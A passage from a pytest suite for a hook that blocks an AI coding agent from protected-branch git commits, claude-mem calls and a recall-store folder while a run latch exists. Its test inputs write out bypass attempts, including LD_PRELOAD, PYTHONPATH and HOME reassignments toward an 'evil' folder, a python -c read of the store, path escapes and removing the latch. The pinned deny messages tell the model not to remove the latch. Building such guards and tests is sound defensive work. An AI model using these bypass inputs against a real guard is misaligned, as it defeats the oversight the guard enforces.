    repo = tmp_path / ("ctl_" + name)
    repo.mkdir()
    _init_repo(repo, "main")

    code, out = _run_hook(_commit_event(repo, command), repo)

    assert code == 0, "%s: benign compound was denied" % name
    assert out is None


def test_quoted_ampersand_in_a_git_value_option_still_denies(tmp_path: Path) -> None:
    """The regression an `&` bolted onto the EXISTING separator sets would cause.

    Splitting on `&` is quote-blind, so `git -c alias.x='a&b' <verb>` tears into
    two fragments that BOTH fail to tokenize and BOTH miss the fallback regex
    (the first carries no verb, the second carries no `git`). Adding `&` as a
    THIRD unioned set keeps the un-split classification that already caught it.
    """
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "main")

    command = "git -c alias.x='a&b' " + _V.split()[1] + " -m wip"
    code, out = _run_hook(_commit_event(repo, command), repo)

    assert code == 2
    assert "Protected-branch" in _reason(out)


_KEYWORD_STRIP_LINE = "        elif head.lower() in _SHELL_KEYWORDS:"
_AMP_SEPARATOR_LINE = '        r"&&|\\|\\||;|\\||&|\\n|\\r",\n'


def test_mutant_without_keyword_stripping_allows_a_compound_write(
    tmp_path: Path,
) -> None:
    """Twin: drop the keyword strip and the compound form is ALLOWED.

    The ALLOW is the point. If the deny survived this mutation, the strip would
    not be what produces it and the tests above would pin nothing.
    """
    mutant = _write_mutant(
        tmp_path,
        "no_keyword_strip",
        _KEYWORD_STRIP_LINE,
        "        elif False:",
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "main")

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo, "if true; then %s -m wip; fi" % _V), repo
    )

    assert code == 0
    assert out is None


def test_mutant_without_the_amp_separator_allows_a_background_write(
    tmp_path: Path,
) -> None:
    """Twin for the `&` set: drop it, and the quote-aware reading that also
    splits at `&`, and `build & <verb>` is ALLOWED again."""
    mutant = _write_mutant_multi(
        tmp_path, "no_amp_separator", [(_AMP_SEPARATOR_LINE, ""), (_QUOTED_READING, "")]
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "main")

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo, "npm run build & %s -m wip" % _V), repo
    )

    assert code == 0
    assert out is None


# ---------------------------------------------------------------------------
# Cross-Session Recall on the local run store (latch v2).
#
# latch-and-guard.md, Guard items 1 to 5, through the CSR-UNIT and CSR-INT rows
# of test-design-epic-cross-session-recall-local-store.md marked PR 2 (each
# test names its row), and Guard item 7, the latch-path rule of decision 11
# (AC-29, AC-30, AC-33), in its own section near the end. Every case runs the
# real hook as a subprocess under a
# present latch whose `store` sits under tmp_path, with HOME and USERPROFILE
# pointed at tmp and ULTRACODE_IMPL_ARTIFACTS at the latch's folder; only the
# parity and separator rows read the hook in-process. On Windows every Bash
# string is built with as_posix() or quoting: POSIX shlex drops unquoted
# backslashes.
#
# Maintainer defaults pinned here, recorded as such:
#   - C-2: a latch with no usable store (unset, a v1 latch, an unreadable
#     latch) still denies every claude-mem call and skips the store-path rule;
#     the latch-path rule still applies to it.
#   - Liveness (decisions 2 and 11): a present latch counts as live, and every
#     deny it causes names the latch path and ends with a note for the person:
#     delete a left-behind latch by hand, and the model must not remove it.
# Choices this change makes on the test design's open points, to confirm:
#   - C-7: `python`, `python3` and `python3.N` may lead an exempt segment, `py`
#     may not. C-8: the script must follow `uv run` or python directly.
#   - C-11: the skill root is the guard's own location (scripts/hooks/../..).
# ---------------------------------------------------------------------------

SCRIPTS = HOOK.parents[1]
_PINNED_RECALL = SCRIPTS / "mem_recall.py"
_PINNED_OBSERVATION = SCRIPTS / "mem_observation.py"
_MEM_COMMON = SCRIPTS / "lib" / "mem_common.py"
_REPO_ROOT = HOOK.parents[4]
_RUN = "epic-7-20260604T172512Z"
_DEAD_RUN = "epic-3-20260101T000000Z"
_WINDOWS_ONLY = pytest.mark.skipif(sys.platform != "win32", reason="Windows path folding")
_NEEDS_GIT = pytest.mark.skipif(not shutil.which("git"), reason="git not on PATH")


def _v2_latch(store: object, **overrides) -> dict:
    """A v2 latch as mem_recall.py latch writes it (green unless overridden)."""
    state = {
        "latch_version": 2,
        "run_id": _RUN,
        "backend": "jsonl",
        "store_ok": True,
        "recall": "on",
        "store": None if store is None else str(store),
        "fingerprint": "0123456789abcdef",
        "created_at": "2026-06-04T17:25:12Z",
    }
    state.update(overrides)
    return state


class _StoreWorld(NamedTuple):
    home: Path
    store: Path
    cwd: Path
    impl: Path
    tmp: Path

    @property
    def latch(self) -> Path:
        return self.impl / ".mem-state.json"

    @property
    def s(self) -> str:
        """The store as a Bash command spells it."""
        return self.store.as_posix()

    @property
    def env(self) -> dict:
        return {
            "HOME": str(self.home),
            "USERPROFILE": str(self.home),
            "ULTRACODE_IMPL_ARTIFACTS": str(self.impl),
        }


@pytest.fixture
def store_world(tmp_path: Path) -> _StoreWorld:
    """A green v2 latch whose store is ~/.ultracode-goal/recall under a tmp home."""
    home = tmp_path / "home"
    store = home / ".ultracode-goal" / "recall"
    cwd = tmp_path / "repo"
    impl = tmp_path / "impl"
    store.mkdir(parents=True)
    cwd.mkdir()
    _write_state(impl, _v2_latch(store))
    return _StoreWorld(home, store, cwd, impl, tmp_path)


def _run_in(
    world: _StoreWorld,
    tool_name: str,
    tool_input: dict,
    *,
    cwd: Path | None = None,
    hook: Path = HOOK,
) -> tuple[int, dict | None]:
    where = cwd or world.cwd
    return _run_mutant_hook(hook, _mem_event(tool_name, where, tool_input), where, world.env)


def _bash(world: _StoreWorld, command: str, **kwargs) -> tuple[int, dict | None]:
    return _run_in(world, "Bash", {"command": command}, **kwargs)


def _person_note(latch: Path) -> str:
    """The tail every latch deny ends with (AC-13, AC-33): addressed to the
    person, naming the latch, and telling the model not to remove it."""
    return (
        "For the user: if no UltraCode-Goal run is active, a run ended without "
        f"removing this latch. Delete {latch} by hand. The model must not try "
        "to remove it itself."
    )


def _assert_latch_denied(code: int, out: dict | None, latch: Path) -> str:
    """A deny the latch causes: it names the latch and ends with the note for
    the person (AC-13, AC-33)."""
    assert code == 2, out
    assert out is not None
    decision = out["hookSpecificOutput"]
    assert decision["permissionDecision"] == "deny"
    reason = decision["permissionDecisionReason"]
    assert reason.startswith("Cross-Session Recall guard: ")
    assert f"The run latch {latch} is present" in reason
    assert reason.endswith(_person_note(latch))
    return reason


def _assert_allowed(code: int, out: dict | None) -> None:
    assert code == 0, out
    assert out is None, out


def _filter_args(world: _StoreWorld) -> str:
    return f"filter --impl-artifacts {world.impl.as_posix()} --store {world.s}"


def _write_args(world: _StoreWorld) -> str:
    return (
        f"write --impl-artifacts {world.impl.as_posix()} --store {world.s} "
        f"--epic 7 --run-id {_RUN} --gate-status PASS --verdict advance"
    )


def _exempt_filter(world: _StoreWorld) -> str:
    return f"uv run {_PINNED_RECALL.as_posix()} {_filter_args(world)}"


# --- Guard item 1: claude-mem, denied under every present latch --------------

_PRESENT_LATCHES = {
    "v1-green-by-old-rules": lambda store: _GREEN_STATE,
    "v1-red": lambda store: {**_GREEN_STATE, "schema_ok": False},
    "v2-store-ok": lambda store: _v2_latch(store),
    "v2-store-not-ok": lambda store: _v2_latch(store, store_ok=False),
    "v2-recall-off": lambda store: _v2_latch(store, recall="off", store_ok=False),
    "zero-byte": lambda store: "",
    "malformed-json": lambda store: "{not: valid json,,,",
    "non-object": lambda store: [1, 2],
    "latch-version-3": lambda store: _v2_latch(store, latch_version=3),
}


@pytest.mark.parametrize("tool_name", _MEM_PLUGIN_TOOLS + _MEM_BARE_TOOLS)
@pytest.mark.parametrize("latch", sorted(_PRESENT_LATCHES))
def test_csr_claude_mem_call_denied_under_every_present_latch(
    store_world: _StoreWorld, latch: str, tool_name: str
) -> None:
    """CSR-UNIT-004 (AC-11, AC-13): every name form, every present latch, no green path."""
    _write_state(store_world.impl, _PRESENT_LATCHES[latch](store_world.store))

    code, out = _run_in(store_world, tool_name, {"query": "x"})

    reason = _assert_latch_denied(code, out, store_world.latch)
    assert f"refusing the claude-mem MCP call {tool_name}." in reason


_INPUT_KEYS = (
    ("Read", "file_path"),
    ("Write", "file_path"),
    ("Edit", "file_path"),
    ("MultiEdit", "file_path"),
    ("NotebookEdit", "notebook_path"),
    ("Glob", "path"),
    ("Glob", "pattern"),
    ("Grep", "path"),
    ("Grep", "glob"),
)
_INPUT_KEY_IDS = [f"{tool}-{key}" for tool, key in _INPUT_KEYS]


def _file_input(tool: str, key: str, value: str) -> dict:
    """A realistic input for one file tool, with `value` under `key`."""
    base = {
        "Read": {},
        "Write": {"content": "x"},
        "Edit": {"old_string": "a", "new_string": "b"},
        "MultiEdit": {"edits": [{"old_string": "a", "new_string": "b"}]},
        "NotebookEdit": {"new_source": "x"},
        "Glob": {"pattern": "*.json"},
        "Grep": {"pattern": "secret"},
    }[tool]
    return {**base, key: value}


@pytest.mark.parametrize("tool,key", _INPUT_KEYS, ids=_INPUT_KEY_IDS)
def test_csr_claude_mem_reach_denied_through_every_input_key(
    store_world: _StoreWorld, tool: str, key: str
) -> None:
    """CSR-UNIT-005 (AC-11): a reach into .claude-mem under a green v2 latch."""
    value = (store_world.home / ".claude-mem" / "claude-mem.db").as_posix()

    code, out = _run_in(store_world, tool, _file_input(tool, key, value))

    reason = _assert_latch_denied(code, out, store_world.latch)
    assert f"refusing a {tool} call whose {key} reaches into '.claude-mem'" in reason


def test_csr_claude_mem_reach_denied_through_bash(store_world: _StoreWorld) -> None:
    """CSR-UNIT-005 (AC-11): the Bash half."""
    code, out = _bash(store_world, "sqlite3 ~/.claude-mem/claude-mem.db .tables")
    _assert_latch_denied(code, out, store_world.latch)


@pytest.mark.parametrize("tool_name", _MEM_PLUGIN_TOOLS + _MEM_BARE_TOOLS)
def test_csr_no_latch_leaves_claude_mem_alone(tmp_path: Path, tool_name: str) -> None:
    """CSR-UNIT-006 (AC-11): outside a run the user's own claude-mem is untouched.

    The matcher and look-alike rows the spec keeps are unchanged above:
    test_risk_matcher_hits_live_claude_mem_names and
    test_risk_matcher_ignores_lookalike_names.
    """
    impl = tmp_path / "impl"  # no latch written
    code, out = _run_hook(
        _mem_event(tool_name, tmp_path, {"query": "x"}),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_allowed(code, out)


@pytest.mark.parametrize("tool_name", _NON_MEM_TOOLS)
def test_csr_lookalike_names_pass_a_v2_latch(store_world: _StoreWorld, tool_name: str) -> None:
    """CSR-UNIT-006: the look-alikes stay allowed under a v2 latch with a store too."""
    code, out = _run_in(store_world, tool_name, {"query": "x"})
    _assert_allowed(code, out)


def test_csr_deny_reason_names_the_latch_and_the_delete_advice(store_world: _StoreWorld) -> None:
    """AC-13 and AC-33 wording, pinned whole on one deny (decisions 2 and 11):
    the stale-latch tail speaks to the person, and tells the model not to try."""
    code, out = _run_in(store_world, "mcp__claude-mem__search", {})

    assert code == 2
    latch = store_world.latch
    assert _reason(out) == (
        "Cross-Session Recall guard: refusing the claude-mem MCP call "
        "mcp__claude-mem__search. UltraCode-Goal no longer uses claude-mem, so "
        "while a run latch is present every claude-mem call is denied. The run "
        f"latch {latch} is present, and a present latch counts as a live "
        "UltraCode-Goal run, whatever its version or colour. For the user: if "
        "no UltraCode-Goal run is active, a run ended without removing this "
        f"latch. Delete {latch} by hand. The model must not try to remove it "
        "itself."
    )


def test_csr_left_behind_latch_keeps_denying_until_deleted(store_world: _StoreWorld) -> None:
    """CSR-UNIT-027 (AC-13): another run's latch, left by a run that died.

    The guard reads no clock and no run id, so the latch denies claude-mem, the
    store path and the model's own attempt to remove it, each reason naming the
    latch and the note for the person, until the person deletes the file by
    hand; then the same calls are allowed (AC-33).
    """
    _write_state(
        store_world.impl,
        _v2_latch(store_world.store, run_id=_DEAD_RUN, created_at="2026-01-01T00:00:00Z"),
    )
    run_file = f"{store_world.s}/local-0123456789abcdef/runs/{_DEAD_RUN}.jsonl"
    calls = (
        ("mcp__plugin_claude-mem_mcp-search__search", {"query": "x"}),
        ("Read", {"file_path": run_file}),
        ("Bash", {"command": f"cat {run_file}"}),
        ("Bash", {"command": f"rm -f {store_world.latch.as_posix()}"}),
    )
    for tool, tool_input in calls:
        code, out = _run_in(store_world, tool, tool_input)
        _assert_latch_denied(code, out, store_world.latch)

    store_world.latch.unlink()  # the person, by hand

    for tool, tool_input in calls:
        code, out = _run_in(store_world, tool, tool_input)
        _assert_allowed(code, out)


def test_csr_latch_the_hook_cannot_look_at_counts_as_present(store_world: _StoreWorld) -> None:
    """Fail closed: in an implementation artifacts folder the hook may not
    search, whether a latch is there cannot be told, so it counts as present.
    A claude-mem call and a change to the latch are still denied."""
    store_world.impl.chmod(0o600)
    try:
        try:
            os.lstat(store_world.latch)
        except PermissionError:
            pass
        else:
            pytest.skip("folder modes do not bind this user")
        reason = _assert_latch_denied(*_run_in(store_world, "mcp__claude-mem__search", {}), store_world.latch)
        assert "refusing the claude-mem MCP call mcp__claude-mem__search." in reason
        write = {"file_path": store_world.latch.as_posix(), "content": "{}"}
        reason = _assert_latch_denied(*_run_in(store_world, "Write", write), store_world.latch)
        assert "refusing a Write call whose file_path names the run latch." in reason
    finally:
        store_world.impl.chmod(0o700)


def test_csr_anything_at_the_latch_path_counts_as_present(store_world: _StoreWorld) -> None:
    """Fail closed: a latch path that holds a folder is a latch that cannot be
    read, so claude-mem is denied, and so is removing it (the latch-path rule
    reads no latch); with no store to read, nothing is denied by store path."""
    store_world.latch.unlink()
    store_world.latch.mkdir()

    code, out = _run_in(store_world, "mcp__claude-mem__search", {})
    _assert_latch_denied(code, out, store_world.latch)
    code, out = _bash(store_world, f"rm -r {store_world.latch.as_posix()}")
    _assert_latch_denied(code, out, store_world.latch)
    _assert_allowed(*_run_in(store_world, "Read", {"file_path": f"{store_world.s}/x"}))


# --- Guard item 2: the store-path rule ----------------------------------------


def _store_spellings(world: _StoreWorld) -> dict[str, str]:
    return {
        "absolute": world.s,
        "tilde": "~/.ultracode-goal/recall",
        "dollar-home": "$HOME/.ultracode-goal/recall",
        "braced-home": "${HOME}/.ultracode-goal/recall",
        "percent-userprofile": "%USERPROFILE%/.ultracode-goal/recall",
        "relative-to-cwd": Path(os.path.relpath(world.store, world.cwd)).as_posix(),
    }


_SPELLINGS = (
    "absolute",
    "tilde",
    "dollar-home",
    "braced-home",
    "percent-userprofile",
    "relative-to-cwd",
)


@pytest.mark.parametrize("channel", ["read", "bash-unquoted", "bash-double-quoted"])
@pytest.mark.parametrize("spelling", _SPELLINGS)
def test_csr_store_spelling_denied(store_world: _StoreWorld, spelling: str, channel: str) -> None:
    """CSR-UNIT-007 (AC-12, AC-23): one deny per accepted spelling and channel."""
    path = f"{_store_spellings(store_world)[spelling]}/runs/x.jsonl"
    if channel == "read":
        code, out = _run_in(store_world, "Read", {"file_path": path})
    elif channel == "bash-unquoted":
        code, out = _bash(store_world, f"cat {path}")
    else:
        code, out = _bash(store_world, f'cat "{path}"')

    reason = _assert_latch_denied(code, out, store_world.latch)
    assert f"names the recall store {store_world.store}." in reason
    assert str(_PINNED_RECALL) in reason and str(_PINNED_OBSERVATION) in reason


@pytest.mark.parametrize(
    "form",
    ["tool --opt={s}/runs/x.jsonl", "FOO={s} cmd", "cat <{s}/runs/x.jsonl"],
    ids=["glued-option", "glued-assignment", "glued-input-redirection"],
)
def test_csr_store_glued_into_a_word_denied(store_world: _StoreWorld, form: str) -> None:
    """CSR-UNIT-007: the glued forms a whole-token comparison would miss."""
    code, out = _bash(store_world, form.format(s=store_world.s))
    _assert_latch_denied(code, out, store_world.latch)


@pytest.mark.parametrize("suffix", ["", "/", "//", "/."], ids=["bare", "slash", "two-slashes", "slash-dot"])
def test_csr_store_root_with_trailing_separators_denied(store_world: _StoreWorld, suffix: str) -> None:
    """CSR-UNIT-007: the store folder itself, with and without trailing separators."""
    root = store_world.s + suffix
    for tool, tool_input in (
        ("Glob", {"pattern": "*", "path": root}),
        ("Read", {"file_path": root}),
        ("Bash", {"command": f"ls {root}"}),
    ):
        code, out = _run_in(store_world, tool, tool_input)
        _assert_latch_denied(code, out, store_world.latch)


def test_csr_store_siblings_and_ancestors_are_allowed(store_world: _StoreWorld) -> None:
    """Control: a name that merely starts like the store, or a folder above it
    (the accepted ancestor-search residual), is not the store."""
    sibling = f"{store_world.s}2/runs/x.jsonl"
    parent = store_world.store.parent.as_posix()
    for tool, tool_input in (
        ("Read", {"file_path": sibling}),
        ("Bash", {"command": f"cat {sibling}"}),
        ("Glob", {"pattern": "**/*.jsonl", "path": parent}),
        ("Bash", {"command": f"ls {parent}"}),
        ("Bash", {"command": "echo 'feat(recall): keep the store out'"}),
    ):
        code, out = _run_in(store_world, tool, tool_input)
        _assert_allowed(code, out)


@_WINDOWS_ONLY
@pytest.mark.parametrize("quoting", ["unquoted", "double-quoted"])
def test_csr_userprofile_backslash_spelling_denied_on_windows(
    store_world: _StoreWorld, quoting: str
) -> None:
    """CSR-UNIT-007, Windows only: %USERPROFILE%\\... with backslashes.

    On POSIX `\\` is not a separator, so this spelling names no store there.
    Unquoted, shlex drops the backslashes and the raw text still reads it.
    """
    path = "%USERPROFILE%\\.ultracode-goal\\recall\\runs\\x.jsonl"
    code, out = _run_in(store_world, "Read", {"file_path": path})
    _assert_latch_denied(code, out, store_world.latch)
    command = f"cat {path}" if quoting == "unquoted" else f'cat "{path}"'
    code, out = _bash(store_world, command)
    _assert_latch_denied(code, out, store_world.latch)


@_WINDOWS_ONLY
@pytest.mark.parametrize(
    "variant",
    ["forward-slashes", "upper-case", "upper-case-forward-slashes", "lower-case"],
)
def test_csr_windows_separator_and_case_folding(store_world: _StoreWorld, variant: str) -> None:
    """CSR-UNIT-008 (AC-12, AC-23), Windows only: a path that differs from the
    store only in separator or letter case is the store."""
    native = str(store_world.store)
    spelled = {
        "forward-slashes": store_world.store.as_posix(),
        "upper-case": native.upper(),
        "upper-case-forward-slashes": store_world.store.as_posix().upper(),
        "lower-case": native.lower(),
    }[variant]
    path = spelled + "\\runs\\x.jsonl"
    code, out = _run_in(store_world, "Read", {"file_path": path})
    _assert_latch_denied(code, out, store_world.latch)
    code, out = _bash(store_world, f'cat "{path}"')
    _assert_latch_denied(code, out, store_world.latch)


@pytest.mark.parametrize("tool,key", _INPUT_KEYS, ids=_INPUT_KEY_IDS)
def test_csr_store_named_in_each_input_key_denied(
    store_world: _StoreWorld, tool: str, key: str
) -> None:
    """CSR-UNIT-009 (AC-12, AC-23): one deny per inspected input key."""
    if key in ("pattern", "glob"):
        value = f"{store_world.s}/**/*.jsonl"
    else:
        value = f"{store_world.s}/runs/x.jsonl"

    code, out = _run_in(store_world, tool, _file_input(tool, key, value))

    reason = _assert_latch_denied(code, out, store_world.latch)
    assert f"refusing a {tool} call whose {key} names the recall store" in reason


@pytest.mark.parametrize(
    "tool,key",
    [("Glob", "pattern"), ("Grep", "glob")],
    ids=["Glob-pattern", "Grep-glob"],
)
def test_csr_relative_pattern_is_taken_from_the_tool_path(
    store_world: _StoreWorld, tool: str, key: str
) -> None:
    """CSR-UNIT-009: a relative pattern under the tool's own `path` reaches the
    store although `path` (an ancestor) does not."""
    tool_input = _file_input(tool, key, "recall/**/*.jsonl")
    tool_input["path"] = store_world.store.parent.as_posix()

    code, out = _run_in(store_world, tool, tool_input)

    reason = _assert_latch_denied(code, out, store_world.latch)
    assert f"whose {key} names the recall store" in reason


@pytest.mark.parametrize("tool,key", _INPUT_KEYS, ids=_INPUT_KEY_IDS)
def test_csr_unrelated_paths_pass_every_file_tool(
    store_world: _StoreWorld, tool: str, key: str
) -> None:
    """CSR-UNIT-009 control: the same tool and key on a path outside the store."""
    value = (store_world.cwd / "src" / "x.py").as_posix()
    code, out = _run_in(store_world, tool, _file_input(tool, key, value))
    _assert_allowed(code, out)


@pytest.mark.parametrize(
    "joiner",
    [" ; ", "\n", " & "],
    ids=["chain", "newline", "background-amp"],
)
def test_csr_store_segment_denied_under_each_separator_set(
    store_world: _StoreWorld, joiner: str
) -> None:
    """CSR-UNIT-010 (AC-12, AC-23): an exempt lead never covers a store-touching
    tail, whichever separator set exposes it."""
    command = f"{_exempt_filter(store_world)}{joiner}cat {store_world.s}/runs/x.jsonl"

    code, out = _bash(store_world, command)

    reason = _assert_latch_denied(code, out, store_world.latch)
    assert "segment 'cat " in reason


def test_csr_each_separator_set_is_load_bearing(guard_module, tmp_path: Path, monkeypatch) -> None:
    """CSR-UNIT-010 twin: drop the sets that expose a tail, and the lexer's
    reading of the whole command beside them (_whole_simple_commands), and it
    hides behind the exempt lead, so each set is what denies its own case where
    the lexer's reading is gone; with the sets gone, that reading alone denies
    it too."""
    store = tmp_path / "home" / ".ultracode-goal" / "recall"
    root = (os.path.normcase(os.path.abspath(store)),)
    cwd = str(tmp_path)
    homes = [str(tmp_path / "home")]
    lead = f"uv run {_PINNED_RECALL.as_posix()} filter --store {store.as_posix()}"
    tail = f"cat {store.as_posix()}/runs/x.jsonl"
    shipped = guard_module._STORE_SEPARATOR_SETS
    lexer_reading = guard_module._whole_simple_commands
    for command, without_its_sets in (
        (f"{lead} ; {tail}", (r"(?!)",)),  # no split at all
        (f"{lead}\n{tail}", shipped[:1]),  # no newline set
        (f"{lead} & {tail}", shipped[:2]),  # no lone-& set
    ):
        assert guard_module._store_segment(command, root, cwd, homes) is not None, command
        monkeypatch.setattr(guard_module, "_STORE_SEPARATOR_SETS", without_its_sets)
        assert guard_module._store_segment(command, root, cwd, homes) is not None, command
        monkeypatch.setattr(guard_module, "_whole_simple_commands", lambda *_args: [])
        assert guard_module._store_segment(command, root, cwd, homes) is None, command
        monkeypatch.setattr(guard_module, "_STORE_SEPARATOR_SETS", shipped)
        monkeypatch.setattr(guard_module, "_whole_simple_commands", lexer_reading)


def _git_classifier_separator_sets() -> tuple[str, ...]:
    """The tuple of patterns the `for separators in (...)` loop of
    _command_write_verbs iterates, read from the hook's syntax tree."""
    tree = ast.parse(_hook_source())
    func = next(
        node
        for node in ast.walk(tree)
        if isinstance(node, ast.FunctionDef) and node.name == "_command_write_verbs"
    )
    loops = [
        node
        for node in ast.walk(func)
        if isinstance(node, ast.For)
        and isinstance(node.target, ast.Name)
        and node.target.id == "separators"
    ]
    assert len(loops) == 1, "the git classifier's separator loop moved"
    assert isinstance(loops[0].iter, ast.Tuple)
    return tuple(ast.literal_eval(element) for element in loops[0].iter.elts)


def test_csr_store_separator_sets_mirror_the_git_classifier(guard_module) -> None:
    """The store rule splits under "each of the guard's three separator sets":
    exactly the patterns _command_write_verbs splits under, in order, so a set
    added to or dropped from either side reds here."""
    assert guard_module._STORE_SEPARATOR_SETS == _git_classifier_separator_sets()
    assert len(guard_module._STORE_SEPARATOR_SETS) == 3


# --- Guard item 3: the pinned script exemption ------------------------------


def _allowed_calls(world: _StoreWorld) -> dict[str, str]:
    recall = _PINNED_RECALL.as_posix()
    observation = _PINNED_OBSERVATION.as_posix()
    impl = world.impl.as_posix()
    filt = _filter_args(world)
    return {
        "uv-run-write": f"uv run {observation} {_write_args(world)}",
        "uv-run-filter": f"uv run {recall} {filt}",
        "uv-run-latch": (
            f"uv run {recall} latch --impl-artifacts {impl} --run-id {_RUN} "
            f"--recall on --store {world.s}"
        ),
        "uv-run-drain": f"uv run {observation} drain --impl-artifacts {impl} --store {world.s}",
        "python-write": f"python {observation} {_write_args(world)}",
        "python3-filter": f"python3 {recall} {filt}",
        "python3-minor-filter": f"python3.11 {recall} {filt}",
        "leading-assignment": f"FOO=1 uv run {recall} {filt}",
        "keyword": f"if true; then uv run {recall} {filt}; fi",
        "paren-group": f"( uv run {recall} {filt} )",
        "glued-paren": f"(uv run {recall} {filt})",
        "brace-group": f"{{ uv run {recall} {filt}; }}",
        "dot-step": f"uv run {SCRIPTS.as_posix()}/./mem_recall.py {filt}",
        "tilde-store": f"uv run {recall} filter --impl-artifacts {impl} --store ~/.ultracode-goal/recall",
        "quoted": f'uv run "{recall}" filter --impl-artifacts "{impl}" --store "{world.s}"',
        "then-unrelated": f"uv run {recall} {filt} && echo done",
    }


_ALLOWED_CALLS = (
    "uv-run-write",
    "uv-run-filter",
    "uv-run-latch",
    "uv-run-drain",
    "python-write",
    "python3-filter",
    "python3-minor-filter",
    "leading-assignment",
    "keyword",
    "paren-group",
    "glued-paren",
    "brace-group",
    "dot-step",
    "tilde-store",
    "quoted",
    "then-unrelated",
)


@pytest.mark.parametrize("name", _ALLOWED_CALLS)
def test_csr_pinned_recall_scripts_are_exempt(store_world: _StoreWorld, name: str) -> None:
    """CSR-UNIT-011 (AC-12): the positive controls. An exemption that fails
    closed turns recall off in every run."""
    code, out = _bash(store_world, _allowed_calls(store_world)[name])
    _assert_allowed(code, out)


@pytest.mark.parametrize(
    "cwd_name,operand",
    [("scripts", "./mem_recall.py"), ("skill-root", "scripts/mem_recall.py")],
    ids=["dot-slash-from-scripts", "relative-from-skill-root"],
)
def test_csr_relative_pinned_path_is_exempt_from_its_own_folder(
    store_world: _StoreWorld, cwd_name: str, operand: str
) -> None:
    """CSR-UNIT-011: a relative path counts when it resolves, from the event's
    cwd, to the pinned script."""
    cwd = SCRIPTS if cwd_name == "scripts" else SCRIPTS.parent
    code, out = _bash(store_world, f"uv run {operand} {_filter_args(store_world)}", cwd=cwd)
    _assert_allowed(code, out)


@pytest.mark.parametrize("joiner", ["&&", "||", ";", "|", "\n", "&"])
def test_csr_compound_with_a_store_segment_denied(store_world: _StoreWorld, joiner: str) -> None:
    """CSR-UNIT-012 (AC-12, AC-23): checked per segment, not on the whole command."""
    command = f"{_exempt_filter(store_world)} {joiner} cat {store_world.s}/runs/x.jsonl"
    code, out = _bash(store_world, command)
    _assert_latch_denied(code, out, store_world.latch)


def _not_exempt_calls(world: _StoreWorld) -> dict[str, str]:
    recall = _PINNED_RECALL.as_posix()
    elsewhere = world.tmp / "x" / "scripts" / "mem_observation.py"
    elsewhere.parent.mkdir(parents=True, exist_ok=True)
    shutil.copyfile(_PINNED_OBSERVATION, elsewhere)
    (world.cwd / "mem_recall.py").write_text("print('not the pinned script')\n", encoding="utf-8")
    payload = f"open('{world.s}/runs/x.jsonl').read()"
    evil = (world.tmp / "evil").as_posix()
    return {
        # CSR-UNIT-013: the path is pinned, not the basename.
        "same-name-elsewhere": f"uv run {elsewhere.as_posix()} write --store {world.s}",
        "dot-slash-from-another-cwd": f"uv run ./mem_recall.py filter --store {world.s}",
        "dotdot-escape": (
            f"uv run {SCRIPTS.as_posix()}/../../evil/scripts/mem_observation.py "
            f"write --store {world.s}"
        ),
        "python-dash-c": f'python -c "{payload}" {recall} filter',
        "uv-run-python-dash-c": f'uv run python -c "{payload}" {recall} filter',
        # C-7 and C-8 as chosen here: the script right after `uv run` or a bare python.
        "option-before-script": f"uv run --with x {recall} filter --store {world.s}",
        "uv-run-python": f"uv run python {recall} filter --store {world.s}",
        "interpreter-by-path": f"/usr/bin/python3 {recall} filter --store {world.s}",
        "py-launcher": f"py {recall} filter --store {world.s}",
        # An assignment that swaps the interpreter or its modules.
        "pythonpath-assignment": f"PYTHONPATH={evil} uv run {recall} filter --store {world.s}",
        "path-assignment": f"PATH={evil}:$PATH python {recall} filter --store {world.s}",
        "uv-assignment": f"UV_PYTHON={evil}/python uv run {recall} filter --store {world.s}",
        # The same, glued to a group opener (bmad review 6).
        "glued-paren-assignment": f"(PYTHONPATH={evil} uv run {recall} filter --store {world.s})",
        # An assignment that moves the home folder, the configuration uv, git
        # or Python read, or the environment the call runs in (bypass review 1).
        "home-assignment": f"HOME={evil} python3 {recall} filter --store {world.s}",
        "userprofile-assignment": f"USERPROFILE={evil} uv run {recall} filter --store {world.s}",
        "appdata-assignment": f"APPDATA={evil} uv run {recall} filter --store {world.s}",
        "xdg-assignment": f"XDG_CONFIG_HOME={evil} uv run {recall} filter --store {world.s}",
        "git-config-assignment": f"GIT_CONFIG_COUNT=1 uv run {recall} filter --store {world.s}",
        "conda-assignment": f"CONDA_PREFIX={evil} uv run {recall} filter --store {world.s}",
        "virtual-env-assignment": f"VIRTUAL_ENV={evil} uv run {recall} filter --store {world.s}",
        "ld-preload-assignment": f"LD_PRELOAD={evil}/x.so uv run {recall} filter --store {world.s}",
    }


_NOT_EXEMPT_CALLS = (
    "same-name-elsewhere",
    "dot-slash-from-another-cwd",
    "dotdot-escape",
    "python-dash-c",
    "uv-run-python-dash-c",
    "option-before-script",
    "uv-run-python",
    "interpreter-by-path",
    "py-launcher",
    "pythonpath-assignment",
    "path-assignment",
    "uv-assignment",
    "glued-paren-assignment",
    "home-assignment",
    "userprofile-assignment",
    "appdata-assignment",
    "xdg-assignment",
    "git-config-assignment",
    "conda-assignment",
    "virtual-env-assignment",
    "ld-preload-assignment",
)


@pytest.mark.parametrize("name", _NOT_EXEMPT_CALLS)
def test_csr_lookalike_recall_calls_are_not_exempt(store_world: _StoreWorld, name: str) -> None:
    """CSR-UNIT-013 (AC-23) and the exemption shape chosen for C-7 and C-8:
    each names the store and is not the pinned call, so it is denied."""
    code, out = _bash(store_world, _not_exempt_calls(store_world)[name])
    _assert_latch_denied(code, out, store_world.latch)


def test_csr_relative_pinned_path_after_a_cd_is_not_exempt(store_world: _StoreWorld) -> None:
    """A `cd` earlier in the command moves where a relative script path lands
    when it runs, so the relative operand stops counting as pinned."""
    evil = store_world.tmp / "evil"
    command = f"cd {evil.as_posix()} && uv run scripts/mem_recall.py {_filter_args(store_world)}"

    code, out = _bash(store_world, command, cwd=SCRIPTS.parent)

    _assert_latch_denied(code, out, store_world.latch)


_REDIRECT_OPS = (">", ">>", "<", "2>", "&>", "1>", ">|", "&>>", "<<<")


@pytest.mark.parametrize("form", ["spaced-into-store", "glued-into-store", "spaced-elsewhere", "glued-elsewhere"])
@pytest.mark.parametrize("op", _REDIRECT_OPS)
